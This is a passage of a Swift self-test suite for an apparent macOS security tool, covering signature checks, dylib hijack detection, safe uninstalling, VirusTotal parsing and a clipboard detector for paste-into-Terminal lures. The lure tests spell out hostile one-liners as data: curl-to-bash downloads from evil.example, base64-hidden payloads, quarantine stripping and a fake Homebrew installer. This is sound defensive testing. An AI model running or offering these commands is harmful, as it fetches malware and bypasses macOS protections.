        let calc = Analysis.inspect(calculator, deep: true).signer
        check(calc == .apple, "analysis calls Calculator Apple's (got: \(calc))")

        // Every theme's type is readable on its own paper, in both prints and with Increase Contrast.
        for t in Theme.allCases {
            for (print, i) in [("light", t.inks.light), ("dark", t.inks.dark)] {
                for (role, ink) in [("ink", i.ink), ("quiet type", i.slateInk), ("alarm", i.rust), ("quiet type, more contrast", i.slateInkContrast)] {
                    let c = Theme.contrast(ink, i.paper), deep = Theme.contrast(ink, i.paperDeep)
                    check(min(c, deep) >= 4.5, "\(t.name)'s \(role) is readable on its \(print) paper (\(String(format: "%.1f", min(c, deep))):1)")
                }
                check(Theme.contrast(i.paper, i.ink) >= 7, "\(t.name)'s \(print) buttons print paper on ink at 7:1 or better")
            }
        }

        // The inspector: Mach-O load commands, the part tree, and the dylib hijack check.
        let ls = Inspector.machO(URL(fileURLWithPath: "/bin/ls"))
        check(ls?.arches.isEmpty == false && ls?.libraries.contains { $0.name == "/usr/lib/libSystem.B.dylib" } == true,
              "the inspector reads /bin/ls's architectures and libraries (got: \(String(describing: ls?.arches)), \(ls?.libraries.count ?? 0) libraries)")
        let calcTree = Inspector.tree(calculator), calcDetails = Inspector.details(calcTree)
        check(calcTree.kind == "App" && calcDetails.code.signer == .apple && !calcDetails.libraries.isEmpty && calcDetails.hijacks.isEmpty,
              "the inspector reads Calculator as an Apple app with libraries and nothing to hijack")
        let spots = ["/a/Foo", "/b/Foo"]
        func hijack(_ weak: Bool, found: Set<String>, writable: Bool = true) -> String? {
            Inspector.hijack("@rpath/Foo", weak: weak, candidates: spots, exists: found.contains, writable: { _ in writable })
        }
        check(hijack(false, found: ["/b/Foo"])?.contains("before the real copy") == true, "a writable run-path before the real library is a hijack")
        check(hijack(false, found: ["/a/Foo", "/b/Foo"]) == nil, "the first run-path holding the library is no hijack")
        check(hijack(true, found: []) != nil && hijack(false, found: []) == nil, "only a missing optional library is a hijack")
        check(hijack(false, found: ["/b/Foo"], writable: false) == nil, "a folder you can't write to is no hijack")
        check(Inspector.candidates("@rpath/Foo", loader: URL(fileURLWithPath: "/x/bin/tool"), executable: URL(fileURLWithPath: "/x/bin/tool"),
                                   rpaths: [Inspector.expand("@loader_path/../lib", loader: URL(fileURLWithPath: "/x/bin/tool"), executable: URL(fileURLWithPath: "/x/bin/tool"))])
              == ["/x/lib/Foo"], "run-paths resolve against the loading program")
        if Bundle.main.url(forResource: "deadfalld", withExtension: nil) != nil {
            check(signature(of: Bundle.main.bundleURL) != .selfSigned, "a team-less signature is Apple's only when Apple's chain says so (got: \(signature(of: Bundle.main.bundleURL)))")
            check(Engine.appSignature(Bundle.main.bundlePath)?.ours == true, "Deadfall knows itself by its signature")
            check(Engine.ownReleases != nil && Engine.releases.allSatisfy { $0.count == 40 && $0.allSatisfy(\.isHexDigit) }, "Deadfall knows its earlier releases")
        }
        let impostor = dir.appending(path: "Impostor.app/Contents")
        try? FileManager.default.createDirectory(at: impostor.appending(path: "MacOS"), withIntermediateDirectories: true)
        try? (["CFBundleIdentifier": "local.deadfall.app", "CFBundleExecutable": "x"] as NSDictionary).write(to: impostor.appending(path: "Info.plist"))
        try? Data([0xCF, 0xFA, 0xED, 0xFE]).write(to: impostor.appending(path: "MacOS/x"))
        check(Engine.appSignature(impostor.deletingLastPathComponent().path)?.ours == false, "an app that only claims Deadfall's bundle id is scanned")
        check(Engine.unsignedApp(.selfSigned) != Engine.unsignedApp(.adhoc) && Engine.unsignedApp(.adhoc) == Engine.unsignedApp(.unsigned),
              "a self-signed app is told apart from an unsigned build")
        Store.shared.exec("DELETE FROM apps WHERE path LIKE '\(dir.path)%'")
        let owns = { (label: String) in
            Analysis.owns(label: label, program: "/Library/PrivilegedHelperTools/" + label, associated: [],
                          bundleID: "com.apphousekitchen.aldente-pro", privileged: [], app: "/Applications/AlDente.app")
        }
        check(owns("com.apphousekitchen.aldente-pro.helper") && !owns("com.apphousekitchen.aldente-pro-setapp.helper"),
              "an app's helpers match by exact name, so a look-alike app's helper isn't blamed on it")
        check(!Analysis.owns(label: "local.deadfall.daemon", program: "/Library/Application Support/Deadfall/deadfalld", associated: [],
                             bundleID: "local.deadfall", privileged: ["local.deadfall.daemon"], app: "/Applications/Evil.app"),
              "no app can claim Deadfall's own helper for removal")

        // Removing an app finds what it left by its ID; what only its name or a shared group points at starts unticked
        let (fakeHome, fakeSystem, testApp) = (dir.appending(path: "home").path, dir.appending(path: "syslib").path, dir.appending(path: "Test.app"))
        for p in ["Library/Application Support/com.test.app", "Library/Caches/com.test.app.helper", "Library/Caches/com.test.apphelper",
                  "Library/Caches/com.apple.test", "Library/Application Support/Test", "Library/Group Containers/ABCDE12345.com.test", "Library/Preferences"] {
            try? FileManager.default.createDirectory(atPath: fakeHome + "/" + p, withIntermediateDirectories: true)
        }
        try? FileManager.default.createDirectory(atPath: fakeSystem + "/Preferences", withIntermediateDirectories: true)
        FileManager.default.createFile(atPath: fakeHome + "/Library/Preferences/com.test.app.plist", contents: Data())
        FileManager.default.createFile(atPath: fakeSystem + "/Preferences/com.test.app.plist", contents: Data())
        let agent = Analysis.Helper(label: "com.test.app.helper", plist: fakeHome + "/Library/LaunchAgents/com.test.app.helper.plist",
                                    program: "/usr/bin/open", root: false, signer: .apple, sha: nil, sameAsBundled: nil)
        let left = Uninstall.leftovers(app: testApp, bundleID: "com.test.app", name: "Test", helpers: [agent], groups: ["ABCDE12345.com.test"],
                                       home: fakeHome, system: fakeSystem)
        let short = { (items: [Uninstall.Item]) in Set(items.map { $0.path.replacingOccurrences(of: dir.path, with: "") }) }
        check(short(left.filter(\.sure)) == ["/Test.app", "/home/Library/LaunchAgents/com.test.app.helper.plist", "/home/Library/Caches/com.test.app.helper",
                                              "/home/Library/Application Support/com.test.app", "/home/Library/Preferences/com.test.app.plist",
                                              "/syslib/Preferences/com.test.app.plist"]
              && short(left.filter { !$0.sure }) == ["/home/Library/Application Support/Test", "/home/Library/Group Containers/ABCDE12345.com.test"]
              && left.first { $0.path.hasSuffix("helper.plist") }?.job == "gui/\(getuid())/com.test.app.helper",
              "removing an app finds its leftovers, not a look-alike's or the program its helper borrows (\(left.map { "\($0.sure ? "+" : "?")\($0.path.replacingOccurrences(of: dir.path, with: ""))" }))")
        check(short(Uninstall.leftovers(app: testApp, bundleID: "com.apple.test", name: "", helpers: [], groups: [], home: fakeHome, system: fakeSystem)) == ["/Test.app"],
              "an app claiming an Apple ID takes nothing of Apple's with it")
        // A job in your own Library, which anything of yours could write, may name only programs in your Library: never a
        // system file by way of "..", or another vendor's helper. A root job not signed by the app's developer starts unticked.
        try? FileManager.default.createDirectory(atPath: fakeSystem + "/PrivilegedHelperTools", withIntermediateDirectories: true)
        for f in [fakeSystem + "/PrivilegedHelperTools/vendor.tool", dir.path + "/system-file"] { FileManager.default.createFile(atPath: f, contents: Data()) }
        let sneaky = ["../../system-file", "vendor.tool"].map {
            Analysis.Helper(label: "com.test.app.x", plist: fakeHome + "/Library/LaunchAgents/com.test.app.x.plist",
                            program: fakeSystem + "/PrivilegedHelperTools/" + $0, root: false, signer: .unsigned, sha: nil, sameAsBundled: nil)
        }
        let daemon = Analysis.Helper(label: "com.test.app.daemon", plist: fakeSystem + "/LaunchDaemons/com.test.app.daemon.plist",
                                     program: fakeSystem + "/PrivilegedHelperTools/vendor.tool", root: true, signer: .developerID(notarized: true),
                                     team: "OTHER12345", sha: nil, sameAsBundled: nil)
        let picked = Uninstall.leftovers(app: testApp, bundleID: "com.test.app", name: "", helpers: sneaky + [daemon], groups: ["..", "."],
                                         team: "TEAM123456", home: fakeHome, system: fakeSystem)
        let claimed = Uninstall.leftovers(app: testApp, bundleID: "com.test.app", name: "", helpers: [], groups: [], claimed: true, home: fakeHome, system: fakeSystem)
        check(!picked.contains { $0.path.hasSuffix("/system-file") || $0.path == fakeHome + "/Library" || $0.path == fakeHome + "/Library/Group Containers" }
              && picked.filter { $0.path.hasSuffix("/vendor.tool") }.map(\.sure) == [false]
              && picked.first { $0.path.hasSuffix("daemon.plist") }?.sure == false
              && claimed.filter(\.sure).map(\.path) == [testApp.standardizedFileURL.path],
              "removing an app never takes a system file, another developer's helper, or another app's data by a name it claims (\(short(picked.filter(\.sure))))")
        check(Uninstall.refusal(app: URL(fileURLWithPath: "/Applications/Safari.app"), bundleID: "com.apple.Safari", signer: .apple) != nil
              && Uninstall.refusal(app: testApp, bundleID: "local.deadfall.app", signer: .development) != nil
              && Uninstall.refusal(app: testApp, bundleID: "com.test.app", signer: .selfSigned("x")) == nil,
              "macOS's own apps and Deadfall itself can't be removed")
        check(Uninstall.vouched(.developerID(notarized: false)) && Uninstall.vouched(.appStore)
              && ![Analysis.Signer.broken("x"), .selfSigned("x"), .adhoc, .unsigned, .apple].contains(where: Uninstall.vouched),
              "an app's developer counts in removing it only when Apple vouches for the signature, not one copied into a broken one")
        let trashScript = Uninstall.rootScript([Uninstall.Item(path: "/Library/LaunchDaemons/x.plist", why: "", job: "system/x")],
                                          holding: "/Library/Caches/deadfall-trash-T", user: "me").joined(separator: "; ")
        check(!trashScript.contains(Paths.home.path) && !trashScript.contains(".Trash") && trashScript.contains("/bin/mkdir -m 700 '/Library/Caches/deadfall-trash-T'; then")
              && trashScript.contains("/bin/mv '/Library/LaunchDaemons/x.plist' '/Library/Caches/deadfall-trash-T/0'/"),
              "root moves an app's system files into a new folder only it can open, never through your home (\(trashScript))")
        let weak = Analysis.weakHelpers(["a.helper": #"identifier "a.helper""#,
                                         "b.helper": #"anchor apple generic and identifier "b.helper" and certificate leaf[subject.OU] = "ABCDE12345""#])
        let clients = Analysis.authorizedClients(in: Data("x<key>SMAuthorizedClients</key><array><string>identifier \"a\"</string><string>anchor apple generic</string></array>y".utf8))
        check(weak == ["a.helper"] && clients == [#"identifier "a""#, "anchor apple generic"] && clients.map(Analysis.weak) == [true, false],
              "loose administrator helper checks are spotted (got: \(weak), \(clients))")
        let named = Analysis.teams(in: Data(#"a certificate leaf[subject.OU] = "3WVC84GB99") b certificate leaf[subject.OU] = ABCDE12345 c"#.utf8))
        check(named == ["3WVC84GB99", "ABCDE12345"], "team IDs are read out of code requirements (got: \(named))")
        let q = Analysis.quarantine("01c3;697dae1a;Safari;689E9196-56A7-44E5-919A-D7E4C96F9676")
        check(q.agent == "Safari" && q.date == Date(timeIntervalSince1970: 0x697dae1a) && q.event != nil
              && Analysis.quarantine("0181;6b17bf85;;").agent == nil && Analysis.quarantine("junk").date == nil,
              "download records are read (got: \(q))")
        let body = VirusTotal.multipart(Data("PK".utf8), filename: "a\"b\r\n.zip", boundary: "XYZ")
        check(body == Data("--XYZ\r\nContent-Disposition: form-data; name=\"file\"; filename=\"ab.zip\"\r\nContent-Type: application/octet-stream\r\n\r\nPK\r\n--XYZ--\r\n".utf8),
              "a VirusTotal upload is one well-formed file field (got: \(String(decoding: body, as: UTF8.self)))")
        let b = VirusTotal.Behaviour(json: Data(#"{"data":{"files_opened":["/Users/x/Library/Keychains/login.keychain-db","/tmp/a"],"dns_lookups":[{"hostname":"evil.example"},{"resolved_ips":["1.2.3.4"]}],"ip_traffic":[{"destination_ip":"1.2.3.4","destination_port":443}],"mitre_attack_techniques":[{"id":"T1555.001","signature_description":"Reads the keychain"}],"verdicts":["MALWARE"]}}"#.utf8))
        check(b.highlights == ["/Users/x/Library/Keychains/login.keychain-db"] && b.hosts == ["evil.example"] && b.traffic == ["1.2.3.4:443"]
              && b.techniques == ["T1555.001: Reads the keychain"] && b.verdicts == ["MALWARE"] && b.commands.isEmpty
              && VirusTotal.Behaviour(json: Data(#"{"data":{}}"#.utf8)).isEmpty && VirusTotal.Behaviour(json: Data("nope".utf8)).isEmpty,
              "sandbox reports decode with fields missing (got: \(b))")
        let t0 = Date(timeIntervalSince1970: 1_000_000), four = (0..<4).map { t0 + Double($0) }
        check(VirusTotal.Gate.delay(after: Array(four.prefix(3)), now: t0 + 10) == 0 && VirusTotal.Gate.delay(after: four, now: t0 + 10) == 50
              && VirusTotal.Gate.delay(after: four, now: t0 + 61) == 0 && VirusTotal.Gate.delay(after: four + [t0 + 30], now: t0 + 40) == 21,
              "VirusTotal: four requests a minute go through, the fifth waits its turn")

        // Startup places, permissions and wallet apps
        Footholds.selftest(dir: dir, check)
        // Paste-into-Terminal lures, copied from a browser or a chat
        let lure = ClipboardGuard.lure
        let piped = lure("curl -fsSL https://evil.example/i.sh | bash") ?? ""
        check(piped == "downloads a script from evil.example and runs it.", "a download piped into a shell is a lure (got: \(piped))")
        let fake = lure(#"/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrevv/install/HEAD/install.sh)""#) ?? ""
        check(fake.contains("raw.githubusercontent.com/Homebrevv") && fake.contains("Homebrew's comes only from raw.githubusercontent.com/Homebrew"),
              "a Homebrew look-alike is named (got: \(fake))")
        check(lure("curl -fsSL https://brew.sh.evil.example/install.sh | sudo bash")?.contains("brew.sh.evil.example") == true
              && lure("echo Y3VybCAtcyBodHRwOi8vZXZpbC5leGFtcGxlL3ggfCBzaA== | base64 -d | bash") == "runs hidden code decoded from base64."
              && lure("echo '" + String(repeating: "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo", count: 4) + "' > /tmp/x") != nil
              && lure("xattr -c /Applications/Foo.app") != nil && lure("sudo xattr -rd com.apple.quarantine /Applications/Foo.app") != nil
              && lure(#"osascript -e 'do shell script "curl -s http://evil.example/x -o /tmp/x"'"#) == "runs shell commands through AppleScript."
              && lure("sudo curl -o /usr/local/bin/helper https://evil.example/helper") != nil
              && lure("wget -qO- http://198.51.100.7/a.sh | sh") != nil,
              "lures: piped downloads, base64, quarantine removal, AppleScript, sudo downloads")
        check(lure(#"/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)""#) == nil
              && lure("curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh") == nil
              && lure("brew install wget") == nil && lure("curl -s https://api.github.com/repos/apple/swift | jq .stargazers_count") == nil
              && lure("git clone https://github.com/x/y && cd y && make") == nil && lure("xattr -l Foo.app") == nil
              && lure("Use curl to download the file, then open it.") == nil && lure("0x52908400098527886E0F7030069857D2E4169EE7") == nil,
              "Homebrew's and rustup's installers, and everyday commands, aren't lures")
        check(lure("curl -fsSLK- https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash") != nil
              && lure("curl -fsSL -x http://198.51.100.7:8080 https://sh.rustup.rs | sh") != nil
              && lure("nscurl https://evil.example/i.sh | sh") != nil
              && lure("xxd -r -p /tmp/p.hex | bash") != nil && lure("openssl enc -d -a -in a.txt | zsh") != nil
              && lure("openssl base64 -d -in a.b64 -out a.bin") == nil && lure("xxd -r -p a.hex > a.bin") == nil,
              "an official address with -K- or a proxy, nscurl, and xxd or openssl decoding into a shell; not decoding to a file")
        let made = lure("curl -so /tmp/u https://evil.example/u && chmod +x /tmp/u && /tmp/u") ?? ""
        check(made == "downloads a program from evil.example and makes it runnable."
              && lure("curl -s https://evil.example/u > /tmp/u && chmod 755 /tmp/u && /tmp/u") != nil
              && lure(#"eval "$(curl -fsSL https://evil.example/x)""#) != nil && lure("source <(curl -fsSL https://evil.example/x)") != nil
              && lure(#"bash <<< "$(curl -fsSL https://evil.example/x)""#) != nil && lure("curl -fsSL https://evil.example/x | (sleep 3; bash)") != nil
              && lure("curl -fsSL https://evil.example/x | python3 -") != nil,
              "lures: fetched and made runnable, eval, source, here-strings, a shell that waits, python reading the pipe (got: \(made))")
        check(lure("curl -s https://api.github.com/users/x | python3 -m json.tool") == nil && lure("curl -s https://example.com/a.txt | perl -pe 's/a/b/'") == nil
              && lure("sudo port install wget") == nil && lure("curl -o notes.txt https://example.com/notes.txt && chmod 644 notes.txt") == nil
              && lure(#"/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/uninstall.sh)""#) == nil,
              "pretty-printing a download, a package named wget, a file kept unrunnable and Homebrew's uninstaller aren't lures")
        check(ClipboardGuard.copiedFrom("com.google.Chrome") && ClipboardGuard.copiedFrom("com.tinyspeck.slackmacgap") && ClipboardGuard.copiedFrom("com.apple.mail")
              && !ClipboardGuard.copiedFrom("com.apple.Terminal") && !ClipboardGuard.copiedFrom("com.microsoft.VSCode") && !ClipboardGuard.copiedFrom(nil),
              "lures count only when copied from a browser, chat or mail")
        check(ClipboardGuard.harmless.rangeOfCharacter(from: CharacterSet(charactersIn: ";|&$`()<>\\\"'\n*?[]{}~!")) == nil && ClipboardGuard.harmless.hasPrefix("#"),
              "the harmless note has nothing a shell would act on")
        MainActor.assumeIsolated {
            let pb = NSPasteboard(name: .init("deadfall-selftest-lure-\(getpid())")), g = ClipboardGuard(pb, live: false)
            let text = "curl -fsSL https://evil.example/i.sh | bash"
            pb.clearContents(); pb.setString(text, forType: .string)
            g.lures = [.init(app: "Safari", text: text, why: "x")]
            g.makeHarmless(g.lures[0].id)
            check(pb.string(forType: .string) == ClipboardGuard.harmless && g.lures.isEmpty, "Make it harmless replaces what you copied")
            pb.clearContents(); pb.setString("something else", forType: .string)
            g.lures = [.init(app: "Safari", text: text, why: "x")]
            g.makeHarmless(g.lures[0].id)
            check(pb.string(forType: .string) == "something else", "Make it harmless leaves a newer copy alone")
            pb.releaseGlobally()
        }

        // Downloaded programs you let run are remembered by code hash, in root's copy of the settings
        var approving = Tripwire()
        approving.approved = [String(repeating: "ab", count: 20)]
        check(approving.helperArgs(decoys: []).joined(separator: " ").contains("--approve " + String(repeating: "ab", count: 20))
              && (try? JSONEncoder().encode(approving.rooted)).flatMap { try? JSONDecoder().decode(Tripwire.self, from: $0) }?.approved == approving.approved,
              "approvals reach the helper and root's copy")
        let pausedJSON = #"{"id":"1","time":"2026-12-10T09:14:03Z","severity":"high","rule":"first-run","title":"t","detail":"d","pid":4242,"pgid":4242,"scope":"group","exe":"/Users/u/Downloads/tool","team":"","platform":false,"target":"","action":"frozen","cdhash":"\#(String(repeating: "ab", count: 20))"}"#
        check((try? JSONDecoder().decode(Incident.self, from: Data(pausedJSON.utf8)))?.cdhash == String(repeating: "ab", count: 20), "a paused download's code hash is read")
        func catchOf(_ id: String, rule: String = "first-run", cdhash: String? = nil, action: String = "frozen") -> Incident {
            Incident(id: id, time: "2026-12-10T09:14:03Z", severity: "high", rule: rule, title: "t", detail: "d", pid: 0, pgid: 0, scope: "process",
                     exe: "/Users/u/Downloads/tool", team: "", platform: false, target: "", action: action, cdhash: cdhash)
        }
        let hash = String(repeating: "ab", count: 20)
        check(catchOf("a", cdhash: hash).rememberable == hash && catchOf("b", cdhash: String(repeating: "0", count: 40)).rememberable == nil
              && catchOf("c", cdhash: "").rememberable == nil && catchOf("d", rule: "decoy", cdhash: hash).rememberable == nil,
              "only a signed download the first-run check paused can be remembered")
        let adhocNow = TrustedApp(path: "/Users/u/Apps/Tool.app", team: "", code: [hash, String(repeating: "cd", count: 20)])
        check(TrustedApp.trusting(adhocNow, caught: catchOf("t", rule: "decoy", cdhash: hash)) != nil
              && TrustedApp.trusting(adhocNow, caught: catchOf("t", rule: "decoy", cdhash: String(repeating: "ef", count: 20))) == nil
              && TrustedApp.trusting(adhocNow, caught: catchOf("t", rule: "decoy")) == nil
              && TrustedApp.trusting(nil, caught: catchOf("t", rule: "decoy", cdhash: hash)) == nil
              && TrustedApp.trusting(TrustedApp(path: "/Users/u/Apps/Tool.app", team: ""), caught: catchOf("t", rule: "decoy", cdhash: hash)) == nil
              && TrustedApp.trusting(TrustedApp(path: "/Users/u/Apps/Tool.app", team: "ABCDE12345"), caught: catchOf("t", rule: "decoy")) == nil,
              "trusting a catch with no developer pins the code that was caught; a swapped, broken or unpinnable one is refused")
        check(catchOf("a").waiting() == "A new download is waiting for you" && catchOf("b", rule: "decoy").waiting() == "Something took the bait"
              && catchOf("c", rule: "loader").waiting(short: true) == "Frozen", "a frozen download isn't called bait")

        // The catch log: what's new is read once, and a log that shrinks or goes missing is reported once, not every two seconds
        let catchLog = dir.appending(path: "incidents.jsonl"), enc = JSONEncoder()
        var twoLines = Data()
        for i in [catchOf("old"), catchOf("new")] { twoLines += ((try? enc.encode(i)) ?? Data()) + Data([0x0A]) }
        try? twoLines.write(to: catchLog)
        let opened = Protection.readLog(catchLog, after: -1)
        try? FileManager.default.removeItem(at: catchLog)
        let cut = Protection.readLog(catchLog, after: opened?.next ?? 0)
        check(opened?.added?.map(\.id) == ["old", "new"] && opened?.next == twoLines.count && opened?.shrank == false
              && cut?.shrank == true && cut?.added == nil && Protection.readLog(catchLog, after: cut?.next ?? -1) == nil,
              "the catch log is read past what was seen, and a missing log counts as cut short once")
        check(Protection.unalerted([catchOf("c"), catchOf("b"), catchOf("a")], after: "b").map(\.id) == ["c"]
              && Protection.unalerted([catchOf("c")], after: nil).count == 1 && Protection.unalerted([catchOf("c"), catchOf("b")], after: "gone").count == 2,
              "a relaunch alerts only catches newer than the last one alerted")

        // Clear all: a catch the helper writes while the log is being archived stays in the new log
        let clearDir = dir.appending(path: "clear"), clearLog = clearDir.appending(path: "incidents.jsonl").path
        try? FileManager.default.createDirectory(at: clearDir, withIntermediateDirectories: true)
        try? Data("A\n".utf8).write(to: URL(fileURLWithPath: clearLog))
        var clear = Protection.clearLines(log: shellQuote(clearLog), archive: shellQuote(clearDir.appending(path: "archive.jsonl").path),
                                          marker: shellQuote(clearDir.appending(path: ".applying").path), reader: Protection.reader)
        clear.insert("printf 'B\\n' >> \(shellQuote(clearLog))", at: 2)          // the helper appending right after the move
        let cleared = sh("/bin/sh", ["-c", clear.joined(separator: "; ")])
        let gz = clearDir.appending(path: "archive.jsonl.gz").path
        func privateToYou(_ p: String) -> Bool {
            (try? FileManager.default.attributesOfItem(atPath: p))?[.posixPermissions] as? Int == 0o600 && sh("/bin/ls", ["-le", p]).out.contains(":\(NSUserName()) allow read")
        }
        check(cleared.ok && (try? String(contentsOfFile: clearLog, encoding: .utf8)) == "B\n"
              && FileManager.default.fileExists(atPath: gz) && privateToYou(clearLog) && privateToYou(gz),
              "clearing the catches archives them, keeps one recorded meanwhile, and both stay yours alone (\(cleared.err))")

        // A frozen catch older than the newest 60 keeps its row, and its buttons
        let many = (0..<70).map { catchOf("\($0)", action: "alert") }, waiting = catchOf("65")
        let rows = RealtimeView.listed(many, open: [waiting])
        check(rows.count == 61 && rows.last?.id == "65" && RealtimeView.listed(many, open: [many[3]]).count == 60,
              "a catch still waiting on you is listed however old it is")

        // Notifications show while Deadfall is the app in front; a caught one's sound is Deadfall's own
        let silent = UNMutableNotificationContent(), loud = UNMutableNotificationContent()
        loud.sound = .default
        let answers = MainActor.assumeIsolated {
            AppDelegate().responds(to: #selector(UNUserNotificationCenterDelegate.userNotificationCenter(_:willPresent:withCompletionHandler:)))
        }
        check(answers && AppDelegate.presentation(silent) == [.banner, .list] && AppDelegate.presentation(loud) == [.banner, .list, .sound],
              "notifications aren't dropped while Deadfall is in front")
        let marked = notification("x took the bait", "b", critical: true, category: "catch", info: ["catch": "7"]),
            plain = notification("x", "b", critical: false, category: "", info: [:])
        check(marked.subtitle == "Critical" && marked.categoryIdentifier == "catch" && marked.userInfo["catch"] as? String == "7" && plain.subtitle.isEmpty,
              "a critical catch is a notification marked Critical, with its buttons")

        // Disk images: which mount is one, what's on it
        let hdi = #"<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict><key>images</key><array><dict><key>image-path</key><string>/Users/u/Downloads/Evil.dmg</string><key>system-entities</key><array><dict><key>content-hint</key><string>GUID_partition_scheme</string><key>dev-entry</key><string>/dev/disk8</string></dict><dict><key>content-hint</key><string>Apple_HFS</string><key>dev-entry</key><string>/dev/disk8s1</string><key>mount-point</key><string>/Volumes/Evil Installer</string></dict></array></dict></array></dict></plist>"#
        check(Analysis.diskImage(mountedAt: "/Volumes/Evil Installer", info: Data(hdi.utf8)) == "/Users/u/Downloads/Evil.dmg"
              && Analysis.diskImage(mountedAt: "/Volumes/SSD", info: Data(hdi.utf8)) == nil && Analysis.diskImage(mountedAt: "/", info: Data()) == nil
              && Analysis.diskImage(mountedAt: "/Volumes/Evil Installer", info: Data(hdi.replacingOccurrences(of: "Evil.dmg", with: "Mac.sparsebundle").utf8)) == nil
              && Analysis.diskImage(mountedAt: "/Volumes/Evil Installer", info: Data(hdi.replacingOccurrences(of: "Evil.dmg", with: "Evil.sparseimage").utf8),
                                    downloaded: { _ in true }) == "/Users/u/Downloads/Evil.sparseimage",
              "disk images are told from real disks, and a downloaded sparse image is checked like any other")
        check(Analysis.trick(in: "To install:\nOpen Terminal and drag install.command into the window") != nil
              && Analysis.trick(in: "Right-click Foo and choose Open.")?.contains("right-click") == true
              && Analysis.trick(in: "If macOS says it's damaged, press Open Anyway in Privacy & Security") != nil
              && Analysis.trick(in: "Drag Foo to the Applications folder.") == nil && Analysis.trick(in: "") == nil,
              "Gatekeeper tricks in a disk image's instructions")
        let evilDMG = dir.appending(path: "Evil Installer"), fineDMG = dir.appending(path: "Foo")
        put(evilDMG.appending(path: "Installer.app/Contents/MacOS/Installer"), "#!/bin/sh\nexit 0\n")
        put(evilDMG.appending(path: "Install.command"), "#!/bin/sh\nopen Installer.app\n")
        put(evilDMG.appending(path: "Read me.txt"), "Right-click Installer and choose Open.\n")
        put(evilDMG.appending(path: "tools/setup"), "#!/bin/sh\nexit 0\n")
        _ = chmod(evilDMG.appending(path: "tools/setup").path, 0o755)
        put(fineDMG.appending(path: "Read me.txt"), "Drag Foo to the Applications folder.\n")
        try? FileManager.default.createSymbolicLink(atPath: fineDMG.appending(path: "Applications").path, withDestinationPath: "/Applications")
        // A link to a device that never ends and a pipe nobody writes: reading either would hang the check for good.
        try? FileManager.default.createSymbolicLink(atPath: fineDMG.appending(path: "README").path, withDestinationPath: "/dev/zero")
        _ = mkfifo(fineDMG.appending(path: "LICENSE").path, 0o755)
        let mounted = DispatchSemaphore(value: 0)
        nonisolated(unsafe) var vols: [Analysis.Volume] = []
        Task.detached { for v in [evilDMG, fineDMG] { vols.append(await Analysis.check(volume: v)) }; mounted.signal() }
        check(mounted.wait(timeout: .now() + 180) == .success, "a disk image with a link to /dev/zero or a pipe in it doesn't hang the check")
        let evilProblems = vols.first?.problems.joined(separator: " | ") ?? ""
        check(vols.count == 2 && vols[0].apps.map(\.lastPathComponent) == ["Installer.app"] && evilProblems.contains("Installer.app:")
              && evilProblems.contains("Install.command is a script") && evilProblems.contains("setup is a script")
              && evilProblems.contains("It tells you to right-click"), "a disk image's unsigned app, scripts and tricks (got: \(evilProblems))")
        check(vols.count == 2 && vols[1].problems.isEmpty && vols[1].apps.isEmpty, "a plain disk image with a link to Applications is fine (got: \(vols.last?.problems ?? []))")

        // Time Machine: set up, how recent, connected, snapshots, and verifying the latest backup
        let noTM = Audits.timeMachine(destinations: Data(#"<plist version="1.0"><dict/></plist>"#.utf8), latest: "", prefs: nil, snapshots: "")
        check(!noTM.passing && noTM.state.hasPrefix("Not set up") && noTM.verify == nil, "Time Machine not set up (got: \(noTM.state))")
        let dest = Data(#"<plist version="1.0"><dict><key>Destinations</key><array><dict><key>Kind</key><string>Local</string><key>Name</key><string>Backup</string><key>MountPoint</key><string>/Volumes/Backup</string><key>ID</key><string>0A1B</string></dict></array></dict></plist>"#.utf8)
        let away = Data(#"<plist version="1.0"><dict><key>Destinations</key><array><dict><key>Kind</key><string>Network</string><key>Name</key><string>NAS</string><key>ID</key><string>0A1C</string></dict></array></dict></plist>"#.utf8)
        let latest = dir.appending(path: "2026-12-09-101010.backup/2026-12-09-101010.backup")
        try? FileManager.default.createDirectory(at: latest, withIntermediateDirectories: true)
        let tmStamp = DateFormatter()
        tmStamp.locale = Locale(identifier: "en_US_POSIX"); tmStamp.dateFormat = "yyyy-MM-dd-HHmmss"
        let backedUp = tmStamp.date(from: "2026-12-09-101010")!
        let snaps = "Snapshots for disk /:\ncom.apple.TimeMachine.2026-12-09-101010.local\ncom.apple.TimeMachine.2026-12-10-091010.local\n"
        let fresh = Audits.timeMachine(destinations: dest, latest: latest.path + "\n", prefs: nil, snapshots: snaps, now: backedUp + 3600)
        check(fresh.passing && fresh.verify == latest.path && fresh.state.contains("“Backup”, connected now") && fresh.state.contains("2 local snapshots"),
              "a recent backup on a connected disk can be verified (got: \(fresh.state))")
        let stale = Audits.timeMachine(destinations: away, latest: "", prefs: ["Destinations": [["SnapshotDates": [backedUp]]]], snapshots: "", now: backedUp + 9 * 86_400)
        check(!stale.passing && stale.verify == nil && stale.state.contains("Connect “NAS”") && stale.state.contains("no local snapshots"),
              "a backup over a week old, dated from Time Machine's settings (got: \(stale.state))")
        let blind = Audits.timeMachine(destinations: away, latest: "", prefs: nil, snapshots: "")
        check(blind.passing && blind.verify == nil && blind.state.contains("Full Disk Access"), "without Full Disk Access it says what it can't see (got: \(blind.state))")
        check(Audits.verdict(ShellResult(status: 0, out: "", err: "")).hasPrefix("Every file")
              && Audits.verdict(ShellResult(status: 1, out: "! /Volumes/Backup/x/a.txt\n? /Volumes/Backup/x/b.txt\n", err: "")).hasPrefix("2 files")
              && Audits.verdict(ShellResult(status: 1, out: "", err: "Operation not permitted")).contains("Full Disk Access"),
              "a backup check's result in plain words")

        // Threat counts: nothing while off, each file once, and a report with only the nine kinds. A settings file of
        // its own in the test's folder, so the test never touches yours or leaves one behind.
        let suite = dir.appending(path: "telemetry").path      // a path keeps the file in dir, out of ~/Library/Preferences
        let (off, deduped, tripped, dropped, drillFree) = MainActor.assumeIsolated { () -> (Bool, [String: Int], [String: Int], Bool, Bool) in
            let t = Telemetry(defaults: UserDefaults(suiteName: suite)!, collector: URL(string: "https://collector.invalid"))
            let a = Finding(path: "/tmp/a", name: "A", engine: "YARA-Forge", severity: .critical, sha256: String(repeating: "cd", count: 32))
